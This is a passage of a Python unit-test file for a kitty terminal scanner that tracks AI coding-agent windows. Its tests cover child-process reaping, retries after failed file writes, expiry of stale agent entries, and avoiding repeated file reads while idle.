        with mock.patch.object(KS, "fg_job", return_value=(["sudo", "-v"], True)):
            KS.scan_prompt(w, 0.0)
            w.screen = "[sudo] password for zork: "
            KS.scan_all()
        path = os.path.join(self.state, "agents.json")
        self.assertTrue(os.path.exists(path), "the scanner published no agents.json")
        self.assertEqual(json.load(open(path))["agents"], [])


class ChildReaperTests(ScanBase):
    def test_scan_timer_reaps_tracked_children_nonblockingly(self):
        import subprocess as sp
        real = sp.Popen([sys.executable, "-c", "pass"])
        # Ensure we use a stub that stays alive on first poll, then returns real's exit code
        polled = []
        class Stub:
            def __init__(self):
                self.done = False
            def poll(self):
                polled.append(self.done)
                return 0 if self.done else None
        stub = Stub()
        KS.track_child(stub)
        KS.scan_all()
        self.assertIn(stub, vars(KS._RT).get("children", []))
        stub.done = True
        KS.scan_all()
        self.assertEqual(vars(KS._RT).get("children", []), [])
        # Also verify a real subprocess exits and is reaped without calling wait()
        KS.track_child(real)
        deadline = time.monotonic() + 2.0
        while real.returncode is None and time.monotonic() < deadline:
            KS.reap_children()
            time.sleep(0.01)
        self.assertEqual(real.returncode, 0)
        self.assertEqual(vars(KS._RT).get("children", []), [])

    def test_autosave_notify_and_checkpoint_children_are_tracked_and_reaped(self):
        created = []
        def fake_popen(*args, **kwargs):
            p = mock.MagicMock()
            p.poll.return_value = None
            created.append(p)
            return p
        w = FakeWindow(5, "claude", PERMISSION)
        w.cwd_of_child = self.state
        self.add(w)
        self.k.boss.listening_on = "unix:/tmp/synthetic-test-sock"
        with mock.patch("kittymux_scan.subprocess.Popen", side_effect=fake_popen), \
                mock.patch("kittymux_scan.shutil.which", return_value="/usr/bin/notify-send"), \
                mock.patch.object(KS, "_notify_enabled", return_value=True), \
                mock.patch.object(KS, "_autosave_enabled", return_value=True), \
                mock.patch.object(KS, "_changes_enabled", return_value=True), \
                mock.patch.object(KS.time, "monotonic", return_value=100.0 + KS.AUTOSAVE_PERIOD + 1):
            KS._maybe_autosave(100.0, {"5"})
            self.assertEqual(KS._maybe_autosave(100.0 + KS.AUTOSAVE_PERIOD + 1, {"5"}), "started")
            self.assertEqual(KS._notify(w, "waiting", "Allow?", "claude"), HANDED)
            self.assertEqual(KS._checkpoint(w, "start", 200.0), "started start")
            self.assertEqual(len(created), 3)
            for p in created:
                self.assertIn(p, vars(KS._RT).get("children", []))
                p.poll.return_value = 0
            KS.scan_all()
        self.assertEqual(vars(KS._RT).get("children", []), [])
        self.assertEqual(vars(KS._RT).get("changes", {}).get("procs", []), [])


class IdleWorkTests(ScanBase):
    def test_failed_removal_retries_even_while_file_is_fresh(self):
        import kittymux_agentsnap as AS
        row = {"window_id": 1, "agent": "claude", "state": "working"}
        self.assertTrue(AS.publish(self.state, os.getpid(), [row], time.time()))
        with mock.patch.object(AS, "_write", side_effect=OSError):
            KS._publish_agents(self.k.boss)
        KS._publish_agents(self.k.boss)
        self.assertEqual(AS._read(AS.path_for(self.state))["agents"], [])

    def test_other_kitty_publishing_after_unlock_still_expires(self):
        import kittymux_agentsnap as AS
        publish = AS.publish
        now = time.time()
        path = AS.path_for(self.state)

        def interleave(*args, **kwargs):
            result = publish(*args, **kwargs)
            publish(self.state, os.getpid() + 1, [{"window_id": 1, "agent": "claude", "state": "working"}], now)
            return result

        with mock.patch.object(AS, "publish", interleave):
            KS._publish_agents(self.k.boss)
        self.assertEqual(len(AS._read(path)["agents"]), 1)
        with mock.patch.object(KS.time, "time", return_value=now + AS.STALE_S + 5), \
                mock.patch.object(AS, "_alive", return_value=True):
            KS._publish_agents(self.k.boss)
        self.assertEqual(AS._read(path)["agents"], [])

    def test_failed_empty_replace_retries_at_heartbeat(self):
        KS._RT.verdicts["1"] = {"state": "working"}
        KS._flush(100)
        KS._RT.verdicts.clear()
        with mock.patch.object(os, "replace", side_effect=OSError):
            KS._flush(101)
        KS._flush(102 + KS.HEARTBEAT, dirty=False)
        with open(KS.scan_path()) as f:
            self.assertEqual(json.load(f), {})

    def test_mute_read_retries_without_file_change(self):
        import kittymux_quiet as Q
        Q.set_muted(self.state, os.getpid(), 1, True)
        with mock.patch("builtins.open", side_effect=OSError):
            self.assertEqual(KS._mutes(), set())
        self.assertEqual(KS._mutes(), {"1"})

    def test_idle_kitty_with_no_agents_does_not_repeat_file_reads_or_writes(self):
        import kittymux_agentsnap as AS
        import kittymux_quiet as Q
        self.add(FakeWindow(1, None, "$ "))
        t = [1000.0]
        with mock.patch.object(KS.time, "monotonic", lambda: t[0]), \
                mock.patch.object(KS, "scan_prompt"):
            KS.scan_all()                                # initial publish of {} and empty agents.json
            scan_file = KS.scan_path()
            self.assertTrue(os.path.exists(scan_file))
            old_mtime = time.time() - 50
            os.utime(scan_file, (old_mtime, old_mtime))
            with mock.patch("kittymux_scan.os.replace", wraps=os.replace) as scan_rep, \
                    mock.patch.object(AS, "publish", wraps=AS.publish) as pub_agents, \
                    mock.patch.object(Q, "load_mutes", wraps=Q.load_mutes) as load_mutes:
                for _ in range(20):                      # 40 idle seconds at SCAN_IDLE = 2.0
                    t[0] += KS.SCAN_IDLE
                    KS.scan_all()
            self.assertEqual(scan_rep.call_count, 0, "idle scan-<pid>.json must not be rewritten when {} is unchanged")
            self.assertEqual(pub_agents.call_count, 0, "idle agents.json must not be locked/read repeatedly when empty and unchanged")
            self.assertEqual(load_mutes.call_count, 0, "absent mutes file must not be opened repeatedly")
            self.assertGreater(os.stat(scan_file).st_mtime, old_mtime, "scan-<pid>.json mtime must still be refreshed for liveness readers")

    def test_idle_scan_recreates_removed_scan_file_and_detects_mute_changes(self):
        import kittymux_quiet as Q
        self.add(FakeWindow(1, None, "$ "))
        t = [1000.0]
        with mock.patch.object(KS.time, "monotonic", lambda: t[0]), \
                mock.patch.object(KS, "scan_prompt"):
            KS.scan_all()
            os.unlink(KS.scan_path())
            t[0] += KS.HEARTBEAT + 1
            KS.scan_all()
            self.assertTrue(os.path.exists(KS.scan_path()), "removed scan-<pid>.json must be recreated on heartbeat")
            Q.set_muted(self.state, os.getpid(), 1, True)
            with mock.patch.object(Q, "load_mutes", wraps=Q.load_mutes) as load_mutes:
                KS.scan_all()                            # reads the new mutes file once
                t[0] += KS.SCAN_IDLE
                KS.scan_all()                            # stat unchanged: no second read
            self.assertEqual(load_mutes.call_count, 1)
